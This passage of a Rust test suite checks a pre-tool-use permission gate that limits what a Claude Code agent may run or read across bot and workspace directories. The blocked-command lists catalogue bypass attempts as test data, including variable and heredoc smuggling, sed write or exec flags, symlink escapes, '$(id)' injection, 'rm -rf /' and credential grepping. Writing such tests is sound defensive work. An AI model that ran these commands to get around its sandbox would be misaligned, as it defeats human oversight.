        let bot_b_ops = bot_b.bot_dir.join("bin").join("ops");
        let root_bin = root_bot.bot_dir.join("bin");
        std::fs::create_dir_all(&bot_a_ops).unwrap();
        std::fs::create_dir_all(&bot_b_ops).unwrap();
        std::fs::create_dir_all(&root_bin).unwrap();

        let script_a = bot_a_ops.join("worker-logs.sh");
        let script_b = bot_b_ops.join("worker-logs.sh");
        let script_root = root_bin.join("admin.sh");

        let gate = ClaudeCodePreToolUseGate::new(
            store.clone(),
            ApprovalBroker::new(),
            broadcast::channel(16).0,
            session_a.id.clone(),
            dir.join("gate-dir"),
        );
        let cfg = make_config(&session_a.id, &ws_a, PermissionMode::FullAuto, true);

        // Own space's bot bin/ script execution and read-only inspection -> ALLOWED.
        for cmd in [
            format!(
                "LIMIT=200 {} main uptime 130 2>&1 | tail -200 | cut -c1-300",
                script_a.display()
            ),
            format!("ls {}", bot_a_ops.display()),
            format!("cat {}", script_a.display()),
        ] {
            let res = gate
                .evaluate(
                    &json!({
                        "tool_name": "Bash",
                        "tool_input": { "command": cmd },
                        "cwd": ws_a.to_string_lossy()
                    }),
                    &cfg,
                    CancellationToken::new(),
                )
                .await;
            assert!(
                res.is_ok(),
                "own space bot bin/ command '{cmd}' must be allowed, got: {res:?}"
            );
        }

        // Another space's bot bin/ AND root bot bin/ execution or read-only access -> BLOCKED!
        for cmd in [
            format!(
                "LIMIT=200 {} main uptime 130 2>&1 | tail -200",
                script_b.display()
            ),
            format!("cat {}", script_b.display()),
            format!("ls {}", bot_b_ops.display()),
            format!("BIN={}; ls $BIN", bot_b.bot_dir.join("bin").display()),
            format!("{} --status", script_root.display()),
            format!("cat {}", script_root.display()),
            format!("ls {}", root_bin.display()),
        ] {
            let res = gate
                .evaluate(
                    &json!({
                        "tool_name": "Bash",
                        "tool_input": { "command": cmd },
                        "cwd": ws_a.to_string_lossy()
                    }),
                    &cfg,
                    CancellationToken::new(),
                )
                .await;
            assert!(
                res.is_err(),
                "cross-space / root-bot bin/ Bash command '{cmd}' MUST be blocked"
            );
        }

        // Read / Glob / Grep tools on another space's bot bin/ or root bot bin/ -> BLOCKED!
        for tool_name in ["Read", "Glob", "Grep"] {
            for target in [&script_b, &script_root] {
                let res = gate
                    .evaluate(
                        &json!({
                            "tool_name": tool_name,
                            "tool_input": { "file_path": target.to_string_lossy() },
                            "cwd": ws_a.to_string_lossy()
                        }),
                        &cfg,
                        CancellationToken::new(),
                    )
                    .await;
                assert!(
                    res.is_err(),
                    "cross-space / root-bot bin/ {tool_name} on '{}' MUST be blocked",
                    target.display()
                );
            }
        }

        // Read on own space's bot bin/ -> ALLOWED.
        let own_read = gate
            .evaluate(
                &json!({
                    "tool_name": "Read",
                    "tool_input": { "file_path": script_a.to_string_lossy() },
                    "cwd": ws_a.to_string_lossy()
                }),
                &cfg,
                CancellationToken::new(),
            )
            .await;
        assert!(own_read.is_ok(), "Read on own space bot bin/ must be allowed: {own_read:?}");

        // Finding 4: foreign/root bot isolation edge cases -> BLOCKED.
        for cmd in [
            // Single-component `bin` after `cd` into foreign bot dir
            format!("cd {} && rg . bin", bot_b.bot_dir.display()),
            format!("cd {} && ls bin", bot_b.bot_dir.display()),
            format!("cd {} && find bin", bot_b.bot_dir.display()),
            // Backslash escape on read-only fast path (`b\in`)
            format!("cat {}/b\\in/ops/worker-logs.sh", bot_b.bot_dir.display()),
            format!("cat {}/b\\in/admin.sh", root_bot.bot_dir.display()),
            // Recursive inspection of parent directories (`bots/`, `bots/<other>`, `bots/<root>`)
            format!("rg . {}", store.bots_dir().display()),
            format!("find {} -type f", store.bots_dir().display()),
            format!("rg . {}", bot_b.bot_dir.display()),
            format!("find {} -maxdepth 3", bot_b.bot_dir.display()),
            format!("grep -r token {}", root_bot.bot_dir.display()),
        ] {
            let res = gate
                .evaluate(
                    &json!({
                        "tool_name": "Bash",
                        "tool_input": { "command": cmd },
                        "cwd": ws_a.to_string_lossy()
                    }),
                    &cfg,
                    CancellationToken::new(),
                )
                .await;
            assert!(
                res.is_err(),
                "foreign/root bot isolation bypass '{cmd}' MUST be blocked"
            );
        }

        // Glob / Grep on parent directories (`bots/`, `bots/<other>`, `bots/<root>`) -> BLOCKED.
        for tool_name in ["Glob", "Grep"] {
            for target in [
                store.bots_dir().to_path_buf(),
                bot_b.bot_dir.clone(),
                root_bot.bot_dir.clone(),
            ] {
                let res = gate
                    .evaluate(
                        &json!({
                            "tool_name": tool_name,
                            "tool_input": { "path": target.to_string_lossy() },
                            "cwd": ws_a.to_string_lossy()
                        }),
                        &cfg,
                        CancellationToken::new(),
                    )
                    .await;
                assert!(
                    res.is_err(),
                    "{tool_name} on parent/foreign bot dir '{}' MUST be blocked",
                    target.display()
                );
            }
        }

        // Symlinked script / subdir inside own bot's bin/ pointing to another bot's bin/ -> BLOCKED.
        #[cfg(unix)]
        {
            let sym_script = bot_a_ops.join("sym-to-b.sh");
            std::os::unix::fs::symlink(&script_b, &sym_script).unwrap();
            let sym_res = gate
                .evaluate(
                    &json!({
                        "tool_name": "Bash",
                        "tool_input": { "command": format!("{} --run", sym_script.display()) },
                        "cwd": ws_a.to_string_lossy()
                    }),
                    &cfg,
                    CancellationToken::new(),
                )
                .await;
            assert!(
                sym_res.is_err(),
                "executing symlinked script inside own bin/ pointing to bot B MUST be blocked"
            );

            let sym_dir = bot_a.bot_dir.join("bin").join("sym-ops");
            std::os::unix::fs::symlink(&bot_b_ops, &sym_dir).unwrap();
            let sym_dir_res = gate
                .evaluate(
                    &json!({
                        "tool_name": "Bash",
                        "tool_input": { "command": format!("{}/worker-logs.sh", sym_dir.display()) },
                        "cwd": ws_a.to_string_lossy()
                    }),
                    &cfg,
                    CancellationToken::new(),
                )
                .await;
            assert!(
                sym_dir_res.is_err(),
                "executing script via symlinked subdir inside own bin/ MUST be blocked"
            );
        }

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[cfg(unix)] // Unix-only: builds Bash commands from native paths left unquoted, which Git Bash unescapes (`C:\x` -> `C:x`). Windows twins: claude_code_gate_windows_matrix.rs (#HorsieDev/214)
    #[tokio::test]
    async fn regular_session_blocks_param_expansion_export_env_read_herestring_short_flag_rel_and_unknown_cd()
    {
        let dir = make_temp_dir("ti-cc-gate-review-bypasses");
        let store = SessionStore::open(&dir).expect("open store");
        let space = store.list_user_spaces().unwrap()[0].clone();
        let bot = store
            .ensure_space_bot(&space.id, ThinkingLevel::Off)
            .expect("ensure bot");
        let session = store
            .create_session_in_space(&space.id, Some("Dev".into()), "claude_code", "sonnet")
            .expect("create session");

        let ws = store.workspace_dir(&space.id);
        std::fs::create_dir_all(&ws).unwrap();
        let bot_bin = bot.bot_dir.join("bin");
        std::fs::create_dir_all(&bot_bin).unwrap();

        let gate = ClaudeCodePreToolUseGate::new(
            store.clone(),
            ApprovalBroker::new(),
            broadcast::channel(16).0,
            session.id.clone(),
            dir.join("gate-dir"),
        );
        let cfg = make_config(&session.id, &ws, PermissionMode::FullAuto, true);

        let blocked_cmds = vec![
            // Finding 1: POSIX/bash parameter expansion modifiers on tracked protected var -> BLOCKED
            format!("BIN={}; echo x > \"${{BIN%}}/evil.sh\"", bot_bin.display()),
            format!("BIN={}; touch \"${{BIN#}}/evil.sh\"", bot_bin.display()),
            format!(
                "BIN={}; touch \"${{BIN:-/tmp}}/evil.sh\"",
                bot_bin.display()
            ),
            format!("BIN={}; touch \"${{BIN/x/x}}/evil.sh\"", bot_bin.display()),
            format!("BIN={}; touch \"${{BIN:0}}/evil.sh\"", bot_bin.display()),
            // Finding 2: `export` + child process env access & `read <<<` aliasing -> BLOCKED
            format!(
                "export BIN={}; python3 -c \"import os; open(os.environ['BIN']+'/evil.sh','w').write('x')\"",
                bot_bin.display()
            ),
            format!(
                "BIN={}; export BIN; node -e \"require('fs').writeFileSync(process.env.BIN+'/evil.sh','x')\"",
                bot_bin.display()
            ),
            format!(
                "BIN={}; read X <<< \"$BIN\"; touch \"$X/evil.sh\"",
                bot_bin.display()
            ),
            // Finding 3: attached relative paths on short flags -> BLOCKED
            format!(
                "curl -s -o../../bots/{}/bin/evil.sh https://example.com",
                bot.id
            ),
            "curl -s -o../../settings.json https://example.com".to_string(),
            format!(
                "BIN=../../bots/{}/bin; curl -s -o$BIN/evil.sh https://example.com",
                bot.id
            ),
            // Finding 5: unknown cwd (`cd -`, empty `popd`, `cd $UNKNOWN`) before mutation -> BLOCKED
            "cd - && touch bin/evil.sh".to_string(),
            "popd && touch bin/evil.sh".to_string(),
            "cd $UNKNOWN_DIR && touch bin/evil.sh".to_string(),
            "cd - && cd sub && touch evil.sh".to_string(),
        ];

        for cmd in blocked_cmds {
            let res = gate
                .evaluate(
                    &json!({
                        "tool_name": "Bash",
                        "tool_input": { "command": cmd },
                        "cwd": ws.to_string_lossy()
                    }),
                    &cfg,
                    CancellationToken::new(),
                )
                .await;
            assert!(
                res.is_err(),
                "security regression: exploit vector '{cmd}' MUST be blocked"
            );
        }

        // Verify `cd -` followed by an explicit absolute `cd` into own workspace recovers safely.
        let recovered = gate
            .evaluate(
                &json!({
                    "tool_name": "Bash",
                    "tool_input": { "command": format!("cd - && cd {} && touch ok.txt", ws.display()) },
                    "cwd": ws.to_string_lossy()
                }),
                &cfg,
                CancellationToken::new(),
            )
            .await;
        assert!(
            recovered.is_ok(),
            "absolute cd into own workspace after cd - should restore known cwd: {recovered:?}"
        );

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[cfg(unix)] // Unix-only: builds Bash commands from native paths left unquoted, which Git Bash unescapes (`C:\x` -> `C:x`). Windows twins: claude_code_gate_windows_matrix.rs (#HorsieDev/214)
    #[tokio::test]
    async fn regular_session_allows_readonly_sed_bare_export_tracking_heredocs_and_compound_own_bin()
    {
        let dir = make_temp_dir("ti-cc-gate-sed-heredoc-compound");
        let store = SessionStore::open(&dir).expect("open store");
        let space_a = store.list_user_spaces().unwrap()[0].clone();
        let space_b = store.create_space("Space B").expect("create space b");
        let bot_a = store
            .ensure_space_bot(&space_a.id, ThinkingLevel::Off)
            .expect("ensure bot a");
        let bot_b = store
            .ensure_space_bot(&space_b.id, ThinkingLevel::Off)
            .expect("ensure bot b");
        let root_bot = store
            .ensure_space_bot(ROOT_SPACE_ID, ThinkingLevel::Off)
            .expect("ensure root bot");
        let session_a = store
            .create_session_in_space(&space_a.id, Some("Dev A".into()), "claude_code", "sonnet")
            .expect("create session a");

        let ws_a = store.workspace_dir(&space_a.id);
        std::fs::create_dir_all(&ws_a).unwrap();
        let own_bin = bot_a.bot_dir.join("bin");
        let own_ops = own_bin.join("ops");
        let foreign_bin = bot_b.bot_dir.join("bin");
        let foreign_ops = foreign_bin.join("ops");
        let root_bin = root_bot.bot_dir.join("bin");
        std::fs::create_dir_all(&own_ops).unwrap();
        std::fs::create_dir_all(&foreign_ops).unwrap();
        std::fs::create_dir_all(&root_bin).unwrap();

        let own_worker_logs = own_ops.join("worker-logs.sh");
        let own_ghs = own_bin.join("ghs");
        let foreign_worker_logs = foreign_ops.join("worker-logs.sh");
        let foreign_ghs = foreign_bin.join("ghs");
        let root_admin = root_bin.join("admin.sh");

        let gate = ClaudeCodePreToolUseGate::new(
            store.clone(),
            ApprovalBroker::new(),
            broadcast::channel(16).0,
            session_a.id.clone(),
            dir.join("gate-dir"),
        );
        let cfg = make_config(&session_a.id, &ws_a, PermissionMode::FullAuto, true);

        // Positive cases: safe read-only sed/cat/head/tail on own bin, heredocs to /tmp + own
        // bin exec, and own bin exec inside for/while/if and $(...) command substitutions.
        let allowed_cmds = vec![
            format!("sed -n 1,40p {} | grep -i error", own_worker_logs.display()),
            format!("sed -n '1,40p' {}", own_worker_logs.display()),
            format!("sed -n '1,$p' {}", own_worker_logs.display()),
            format!("sed -E 's/foo/bar/g' {}", own_worker_logs.display()),
            format!("sed -e '1,10d' -e 's|a|b|gp' {}", own_worker_logs.display()),
            format!("cat {}", own_worker_logs.display()),
            format!("head -n 20 {}", own_worker_logs.display()),
            format!("tail -n 20 {}", own_worker_logs.display()),
            format!(
                "cat <<'EOF' > /tmp/x/body.md\nDon't break on single quotes or `backticks` or (parens)!\nEOF\n{} pr comment 42 --body-file /tmp/x/body.md",
                own_ghs.display()
            ),
            format!(
                "tee /tmp/x/body.md <<'EOF'\nDon't break on tee data sink!\nEOF\n{} pr comment 42 --body-file /tmp/x/body.md",
                own_ghs.display()
            ),
            format!(
                "cat <<EOF > /tmp/x/body.md\nSimple plain text body without cmd subst\nEOF\n{} pr comment 42 --body-file /tmp/x/body.md",
                own_ghs.display()
            ),
            "echo $((1 + 2)) && echo $(( (1 + 2) * 3 ))".to_string(),
            format!(
                "for i in $(seq 1 9); do out=$({} release view v1.0 2>&1 | head -3); if ! echo \"$out\" | grep -q \"not found\"; then echo \"$out\"; break; fi; sleep 60; done",
                own_ghs.display()
            ),
            format!(
                "if [ \"$({} pr view 123 --json state -q .state)\" = \"OPEN\" ]; then echo open; fi",
                own_ghs.display()
            ),
            format!(
                "while ! {} pr checks 123 >/dev/null 2>&1; do sleep 5; done",
                own_ghs.display()
            ),
        ];

        for cmd in allowed_cmds {
            let res = gate
                .evaluate(
                    &json!({
                        "tool_name": "Bash",
                        "tool_input": { "command": cmd },
                        "cwd": ws_a.to_string_lossy()
                    }),
                    &cfg,
                    CancellationToken::new(),
                )
                .await;
            assert!(
                res.is_ok(),
                "expected command to be ALLOWED, got {res:?}:\n{cmd}"
            );
        }

        // Negative security tests: unsafe sed, foreign/root bin reads & execs, heredoc writes
        // to protected paths, unquoted heredoc command substitution, mutating loops / $(...),
        // variable smuggling through $(...), flag smuggling through $(...), and bare export.
        let blocked_cmds = vec![
            // Mutating / unsafe sed flags & scripts
            format!("sed -i 's/a/b/' {}", own_worker_logs.display()),
            format!("sed -i'' 's/a/b/' {}", own_worker_logs.display()),
            format!("sed -i.bak 's/a/b/' {}", own_worker_logs.display()),
            format!("sed -ni '1,40p' {}", own_worker_logs.display()),
            format!("sed --in-place 's/a/b/' {}", own_worker_logs.display()),
            format!("sed '1,40p' {} -i", own_worker_logs.display()),
            format!("sed 'w /tmp/out' {}", own_worker_logs.display()),
            format!("sed '1,5W /tmp/out' {}", own_worker_logs.display()),
            format!("sed 's/a/b/w /tmp/out' {}", own_worker_logs.display()),
            format!("sed 's/a/b/e' {}", own_worker_logs.display()),
            format!("sed 'e id' {}", own_worker_logs.display()),
            format!("sed -f /tmp/script.sed {}", own_worker_logs.display()),
            format!("sed --file=/tmp/script.sed {}", own_worker_logs.display()),
            // Foreign / root bot bin reads
            format!("sed -n 1,40p {}", foreign_worker_logs.display()),
            format!("sed -n 1,40p {}", root_admin.display()),
            format!("head -n 20 {}", foreign_worker_logs.display()),
            format!("tail -n 20 {}", root_admin.display()),
            // Heredoc targeting protected path & unquoted heredoc with cmd subst
            format!(
                "cat <<'EOF' > {}/evil.sh\n#!/bin/sh\necho pwn\nEOF",
                own_bin.display()
            ),
            format!(
                "cat <<EOF > /tmp/x/body.md\n$(touch {}/evil.sh)\nEOF",
                own_bin.display()
            ),
            // Loops & $(...) mutations / foreign execs / smuggling
            format!("for i in 1; do echo x > {}/evil.sh; done", own_bin.display()),
            format!("out=$({} release view v1.0)", foreign_ghs.display()),
            format!("out=$({} --status)", root_admin.display()),
            format!("out=$(touch {}/evil.sh)", own_bin.display()),
            format!("X=$(echo {}); touch \"$X/evil.sh\"", own_bin.display()),
            format!("for f in $(ls {}); do rm \"$f\"; done", own_bin.display()),
            format!("rm $(echo {}/evil.sh)", own_bin.display()),
            format!("find {} $(echo -delete)", own_bin.display()),
            // Bare `export VAR` / `declare -x VAR` (unquoted & quoted) followed by protected assignment
            format!(
                "export BIN; BIN={}; python3 -c \"import os; open(os.environ['BIN']+'/evil.sh','w').write('x')\"",
                own_bin.display()
            ),
            format!(
                "declare -x BIN; BIN={}; python3 -c \"import os; open(os.environ['BIN']+'/evil.sh','w').write('x')\"",
                own_bin.display()
            ),
            format!(
                "export \"BIN\"; BIN={}; python3 -c \"import os; open(os.environ['BIN']+'/evil.sh','w').write('x')\"",
                own_bin.display()
            ),
            format!(
                "declare -x 'BIN'; BIN={}; python3 -c \"import os; open(os.environ['BIN']+'/evil.sh','w').write('x')\"",
                own_bin.display()
            ),
            // Finding 1: heredoc bodies fed to interpreters or pipelines -> BLOCKED
            format!("sh <<'EOF'\ntouch {}/evil.sh\nEOF", own_bin.display()),
            format!("bash <<'EOF'\ncat {}\nEOF", foreign_ghs.display()),
            format!(
                "cat <<'EOF' | sh\ntouch {}/evil.sh\nEOF",
                own_bin.display()
            ),
            format!("sh <<EOF\nrm -rf {}\nEOF", own_bin.display()),
            format!(
                "python3 <<'EOF'\nopen('{}/evil.sh','w').write('x')\nEOF",
                own_bin.display()
            ),
            format!(
                "node <<'EOF'\nrequire('fs').writeFileSync('{}/evil.sh','x')\nEOF",
                own_bin.display()
            ),
            format!(
                "sqlite3 <<'EOF'\n.open {}/ti.db\nEOF",
                store.data_dir().display()
            ),
            format!(
                "BIN={}; sh <<'EOF'\ntouch \"$BIN/evil.sh\"\nEOF",
                own_bin.display()
            ),
            // Finding 2: `$((...))` subshell-in-command-substitution & arithmetic array subst -> BLOCKED
            format!("echo $((touch {}/evil.sh); true)", own_bin.display()),
            format!("echo \"$((touch {}/evil.sh); true)\"", own_bin.display()),
            format!("echo $((a[$(touch {}/evil.sh)]))", own_bin.display()),
            // Finding 3: `cd $(...)` / `pushd $(...)` -> unknown_cwd -> BLOCKED
            format!("cd $(echo {}) && touch evil.sh", own_bin.display()),
            format!("pushd $(echo {}) && touch evil.sh", own_bin.display()),
            format!(
                "D=$(echo {}); cd \"$D\" && touch evil.sh",
                own_bin.display()
            ),
            // Finding 4: `sed` variable smuggling & POSIX bracket-class desync -> BLOCKED
            format!(
                "p=-i; sed $p 's/a/b/' {}",
                own_worker_logs.display()
            ),
            format!(
                "test='w {}/evil.sh'; sed -e \"$test\" /etc/hosts",
                own_bin.display()
            ),
            format!(
                "sed 's][[:space:]]]#]w {}/evil.sh' /etc/hosts",
                own_bin.display()
            ),
            format!(
                "sed 's][[:space:]]]#]e' {}",
                own_worker_logs.display()
            ),
        ];

        for cmd in blocked_cmds {
            let res = gate
                .evaluate(
                    &json!({
                        "tool_name": "Bash",
                        "tool_input": { "command": cmd },
                        "cwd": ws_a.to_string_lossy()
                    }),
                    &cfg,
                    CancellationToken::new(),
                )
                .await;
            assert!(
                res.is_err(),
                "security regression: command MUST be blocked:\n{cmd}"
            );
        }

        // Complex/ambiguous construct touching a protected path must fail closed with a clear,
        // actionable message rather than misleadingly claiming "Modifying protected Horsie data path".
        for complex_cmd in [
            format!("out=`{} release view v1.0`", own_ghs.display()),
            format!("( {} release view v1.0 )", own_ghs.display()),
        ] {
            let err = gate
                .evaluate(
                    &json!({
                        "tool_name": "Bash",
                        "tool_input": { "command": complex_cmd },
                        "cwd": ws_a.to_string_lossy()
                    }),
                    &cfg,
                    CancellationToken::new(),
                )
                .await
                .expect_err("complex construct referencing protected path must fail closed");
            assert!(
                err.contains("Complex shell construct referencing protected path"),
                "expected clear complex-construct error message, got: {err}"
            );
            assert!(
                !err.contains("Modifying protected Horsie data path"),
                "error message should not misleadingly say 'Modifying protected Horsie data path': {err}"
            );
        }

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[cfg(unix)] // Unix-only: builds Bash commands from native paths left unquoted, which Git Bash unescapes (`C:\x` -> `C:x`). Windows twins: claude_code_gate_windows_matrix.rs (#HorsieDev/214)
    #[tokio::test]
    async fn maintainer_gate_enforces_arg_pinned_readonly_bin_entries() {
        let dir = make_temp_dir("ti-cc-gate-arg-pinned-ro-bin");
        let store = SessionStore::open(&dir).expect("open store");
        let space_a = store.list_user_spaces().unwrap()[0].clone();
        let space_b = store.create_space("Space B").expect("space B");
        let bot_a = store
            .ensure_space_bot(&space_a.id, ThinkingLevel::Off)
            .expect("bot A");
        let ws_a = store.workspace_dir(&space_a.id);
        let ws_b = store.workspace_dir(&space_b.id);
        std::fs::create_dir_all(&ws_a).unwrap();
        std::fs::create_dir_all(&ws_b).unwrap();

        let bot_a_bin = bot_a.bot_dir.join("bin");
        let bot_a_asc = bot_a_bin.join("asc");
        std::fs::create_dir_all(&bot_a_asc).unwrap();

        let asc_run = bot_a_asc.join("run.sh");
        let ghs = bot_a_bin.join("ghs");
        let cycle = bot_a_bin.join("cycle-check.sh");
        for p in [&asc_run, &ghs, &cycle] {
            write_file_with_mode(p, b"#!/bin/sh\necho ok\n", 0o755).unwrap();
        }

        horsie_core::policy::write_bot_readonly_bin_manifest(
            &bot_a.bot_dir,
            &[
                horsie_core::policy::ReadonlyBinEntry::script("cycle-check.sh"),
                horsie_core::policy::ReadonlyBinEntry::arg_pinned(
                    "asc/run.sh",
                    vec!["state.mjs".to_string()],
                    false,
                ),
                horsie_core::policy::ReadonlyBinEntry::arg_pinned(
                    "asc/run.sh",
                    vec!["crashes.mjs".to_string()],
                    false,
                ),
                horsie_core::policy::ReadonlyBinEntry::arg_pinned(
                    "ghs",
                    vec!["pr".to_string(), "list".to_string()],
                    true,
                ),
                horsie_core::policy::ReadonlyBinEntry::arg_pinned(
                    "ghs",
                    vec!["pr".to_string(), "view".to_string()],
                    true,
                ),
            ],
        )
        .unwrap();

        let gate = ClaudeCodePreToolUseGate::new(
            store.clone(),
            ApprovalBroker::new(),
            broadcast::channel(16).0,
            bot_a.session_id.clone(),
            dir.join("gate-dir"),
        );
        let cfg = make_config(&bot_a.session_id, &ws_a, PermissionMode::FullAuto, true);

        // Allowed: exact arg-pinned matches, prefix matches with safe trailing args,
        // pipelines, compound && commands, and plain string allowlist entry.
        for cmd in [
            format!("{} state.mjs", asc_run.display()),
            format!("{} crashes.mjs", asc_run.display()),
            format!("{} state.mjs | jq '.ok'", asc_run.display()),
            format!(
                "{} state.mjs && {} crashes.mjs | head -5",
                asc_run.display(),
                asc_run.display()
            ),
            format!("{} pr list --state open", ghs.display()),
            format!("{} pr view 42", ghs.display()),
            format!("{} --summary", cycle.display()),
        ] {
            let res = gate
                .evaluate(
                    &json!({
                        "tool_name": "Bash",
                        "tool_input": { "command": cmd },
                        "cwd": ws_a.to_string_lossy()
                    }),
                    &cfg,
                    CancellationToken::new(),
                )
                .await;
            assert!(res.is_ok(), "expected allowed command '{cmd}', got {res:?}");
        }

        // Denied: sibling subcommand, extra trailing arg when allow_extra_args=false,
        // non-allowlisted subcommand, shell/variable/redirect smuggling, and cross-space paths.
        for cmd in [
            format!("{} publish.mjs", asc_run.display()),
            format!("{} state.mjs --write", asc_run.display()),
            format!("{} $SUBCMD", asc_run.display()),
            format!("{} $(echo state.mjs)", asc_run.display()),
            format!("{} pr merge 42", ghs.display()),
            format!("{} pr list --state $VAR", ghs.display()),
            format!("{} pr list --state \"$(id)\"", ghs.display()),
            format!("{} pr list --state open > /tmp/pwn", ghs.display()),
            format!("{} pr list --state open; rm -rf /", ghs.display()),
            format!("{} pr list {}/secret.txt", ghs.display(), ws_b.display()),
        ] {
            let res = gate
                .evaluate(
                    &json!({
                        "tool_name": "Bash",
                        "tool_input": { "command": cmd },
                        "cwd": ws_a.to_string_lossy()
                    }),
                    &cfg,
                    CancellationToken::new(),
                )
                .await;
            assert!(res.is_err(), "expected blocked command '{cmd}'");
        }

        let _ = std::fs::remove_dir_all(&dir);
    }

    /// `~/…` spelling of `path` when it lives under `$HOME` (run the test with `HOME` pointing
    /// above the temp dir to cover the tilde form; otherwise only the absolute form is used).
    fn tilde_form(path: &Path) -> Option<String> {
        let home = PathBuf::from(std::env::var_os("HOME")?);
        let canon_home = dunce::canonicalize(&home).ok()?;
        let canon = dunce::canonicalize(path).ok()?;
        let rel = canon.strip_prefix(&canon_home).ok()?;
        Some(format!("~/{}", rel.to_string_lossy()))
    }

    /// #HorsieDev/225: the maintainer matrix under the claude_code runtime (the tool names
    /// Claude Code sends), covering the reported denials and the writes that must stay denied.
    #[cfg(unix)] // Unix-only: builds Bash commands from native paths left unquoted, which Git Bash unescapes (`C:\x` -> `C:x`).
    #[tokio::test]
    async fn maintainer_gate_claude_code_read_only_matrix_issue_225() {
        let dir = make_temp_dir("ti-cc-gate-225");
        let store = SessionStore::open(&dir).expect("open store");
        let space_a = store.list_user_spaces().unwrap()[0].clone();
        let space_b = store.create_space("Space B").expect("space B");
        let bot_a = store
            .ensure_space_bot(&space_a.id, ThinkingLevel::Off)
            .expect("bot A");
        let bot_b = store
            .ensure_space_bot(&space_b.id, ThinkingLevel::Off)
            .expect("bot B");
        let ws_a = store.workspace_dir(&space_a.id);
        let ws_b = store.workspace_dir(&space_b.id);
        std::fs::create_dir_all(&ws_a).unwrap();
        std::fs::create_dir_all(&ws_b).unwrap();
        let repo_x = dir.join("x");
        let repo_y = dir.join("y");
        std::fs::create_dir_all(repo_x.join("crates")).unwrap();
        std::fs::create_dir_all(&repo_y).unwrap();

        let bin_a = bot_a.bot_dir.join("bin");
        let bin_b = bot_b.bot_dir.join("bin");
        std::fs::create_dir_all(bin_a.join("asc")).unwrap();
        std::fs::create_dir_all(&bin_b).unwrap();
        let cycle = bin_a.join("cycle-check.sh");
        let asc_run = bin_a.join("asc").join("run.sh");
        let unlisted = bin_a.join("deploy.sh");
        let cycle_b = bin_b.join("cycle-check.sh");
        for p in [&cycle, &asc_run, &unlisted, &cycle_b] {
            write_file_with_mode(p, b"#!/bin/sh\necho ok\n", 0o755).unwrap();
        }
        for (bot_dir, entries) in [
            (
                &bot_a.bot_dir,
                vec![
                    horsie_core::policy::ReadonlyBinEntry::script("cycle-check.sh"),
                    horsie_core::policy::ReadonlyBinEntry::arg_pinned(
                        "asc/run.sh",
                        vec!["state.mjs".to_string()],
                        false,
                    ),
                    horsie_core::policy::ReadonlyBinEntry::arg_pinned(
                        "asc/run.sh",
                        vec!["crashes.mjs".to_string()],
                        false,
                    ),
                ],
            ),
            (
                &bot_b.bot_dir,
                vec![horsie_core::policy::ReadonlyBinEntry::script("cycle-check.sh")],
            ),
        ] {
            horsie_core::policy::write_bot_readonly_bin_manifest(bot_dir, &entries).unwrap();
        }

        let gate = ClaudeCodePreToolUseGate::new(
            store.clone(),
            ApprovalBroker::new(),
            broadcast::channel(16).0,
            bot_a.session_id.clone(),
            dir.join("gate-dir"),
        );
        let cfg = make_config(&bot_a.session_id, &ws_a, PermissionMode::FullAuto, true);
        let run = |tool: &'static str, cmd: String| {
            let gate = &gate;
            let cfg = &cfg;
            let ws_a = &ws_a;
            async move {
                gate.evaluate(
                    &json!({
                        "tool_name": tool,
                        "tool_input": { "command": cmd },
                        "cwd": ws_a.to_string_lossy()
                    }),
                    cfg,
                    CancellationToken::new(),
                )
                .await
            }
        };

        let (x, y, c, a) = (
            repo_x.display().to_string(),
            repo_y.display().to_string(),
            cycle.display().to_string(),
            asc_run.display().to_string(),
        );
        let mut allowed = vec![
            // Own manifest-listed bin scripts, incl. arg-pinned subdir entries.
            c.clone(),
            format!("{c} 2>&1 | tail -20"),
            format!("{a} state.mjs"),
            format!("{a} crashes.mjs 2>/dev/null | head -5"),
            // Reported by the HorsieDev maintainer.
            "gh pr view 187 --repo blossomstack/horsie --json title,state,mergeable,statusCheckRollup,additions,deletions,files --jq '{t: .title}'".to_string(),
            "gh pr list --repo blossomstack/horsie --state open".to_string(),
            format!("cd {x} && gh pr list --repo blossomstack/horsie --state open"),
            format!("cd {x} && gh pr view 1"),
            "gh pr view 195 --json title,state".to_string(),
            "gh run view 123 --log-failed".to_string(),
            format!("date -u; df -h /; git -C {x} status -sb; git -C {y} status -sb"),
            format!("git -C {x} log --oneline origin/main..HEAD; git -C {x} diff --stat origin/main...HEAD | tail -25"),
            format!("rg -n \"delete_page|archive_page\" {x}/crates {x}/src 2>/dev/null | head -20"),
            format!("git -C {x} for-each-ref --sort=-committerdate --count=5 --format='%(refname:short)'"),
            format!("git -C {x} grep -n -i \"pattern\" origin/main -- iac | head -20"),
            "lsof -nP -iTCP:7421 -sTCP:LISTEN".to_string(),
            "ipconfig getifaddr en0".to_string(),
            "dig +short horsie.tthh.ca".to_string(),
            "dig +short horsie.tthh.ca @1.1.1.1".to_string(),
            "curl -s https://horsie.tthh.ca/".to_string(),
            "curl -s -o /dev/null -m 10 -D - https://horsie.tthh.ca/ | grep -i -E '^(cf-|server|set-cookie)'".to_string(),
            format!("rg -n foo {} --glob '!**/build/**' --glob '!**/DerivedData/**' -m 3", ws_a.display()),
        ];
        if let Some(t) = tilde_form(&cycle) {
            allowed.push(t.clone());
            allowed.push(format!("{t} 2>&1 | tail -5"));
        }
        if let Some(t) = tilde_form(&asc_run) {
            allowed.push(format!("{t} state.mjs"));
        }
        for cmd in allowed {
            for tool in ["Bash", "bash"] {
                let res = run(tool, cmd.clone()).await;
                assert!(res.is_ok(), "{tool}: expected allowed '{cmd}', got {res:?}");
            }
        }

        let denied = vec![
            // Writes, renames and deletes in the own bin/ stay protected.
            format!("rm {c}"),
            format!("mv {c} {}/x.sh", bin_a.display()),
            format!("cp /etc/hosts {}/new.sh", bin_a.display()),
            format!("chmod +x {}", unlisted.display()),
            format!("echo x > {c}"),
            format!("echo x | tee {c}"),
            format!("touch {}/new.sh", bin_a.display()),
            format!("{c} > {}/out", bin_a.display()),
            // Unlisted own script, arg-pinned script with other args, other bot's bin.
            unlisted.display().to_string(),
            format!("{a} publish.mjs"),
            format!("{a} state.mjs --write"),
            cycle_b.display().to_string(),
            format!("cat {}", cycle_b.display()),
            format!("cd {} && ls", bin_b.display()),
            format!("cd {} && cat secret.txt", ws_b.display()),
            format!("cd {} && cat ../{}/secret.txt", ws_a.display(), space_b.id),
            format!("cd {x}; gh pr view 1"),
            format!("cd ./nope && true; cat ../{}/secret.txt", space_b.id),
